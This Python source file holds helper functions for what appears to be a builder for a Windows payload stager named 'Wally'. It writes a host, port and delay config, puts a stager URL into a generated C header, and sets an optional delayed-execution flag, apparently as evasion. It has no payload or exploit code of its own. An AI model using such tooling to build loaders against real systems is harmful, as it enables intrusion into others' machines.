import json, os


def write_config(host, filename, port, method, delay, config_path):
    config = {
        "host": host,
        "filename": filename,
        "port": port,
        "method": method,
        "delay": delay,
    }

    json_object = json.dumps(config, indent=4)
    with open(config_path, "w") as json_file:
        json_file.write(json_object)
        print("New configuration:")
        print("[+] Configuration written to config.json")
        print(f"\t{json_object}")



def write_to_stage_h(formatted_url, sln_path):
    # Define the output file
    stage_file = os.path.join(sln_path, "Wally-CodeBase", "Include", "Stage.h")

    # Delete the file if it already exists
    if os.path.exists(stage_file):
        os.remove(stage_file)

    # Write the formatted URL to Stage.h
    with open(stage_file, "w") as file:
        file.write(
            f"#pragma once\n#include <windows.h>\n#ifndef STAGER_H\n#define STAGER_H\n\n{formatted_url}\n\n#endif // STAGER_H\n"
        )
    print(f"[+] Written to: {stage_file}")

def write_to_options_h(delay,WALLY_PATH):
    stage_file = os.path.join(WALLY_PATH, "Wally-CodeBase/Include/Options.h")

    content = [
        "#pragma once",
        "",
    ]

    if delay.get("enabled"):
        content.append("#define DELAY")
        content.append("")
        content.append("#ifdef DELAY")
        content.append(f"FLOAT fDelayTime = {delay["duration_m"]};  // Delay execution for {delay["duration_m"]} minute")
        content.append("#endif")

    with open(stage_file, "w") as file:
        file.write("\n".join(content) + "\n")

    print(f"[+] Written to: {stage_file} (enabled={delay.get('enabled')})")
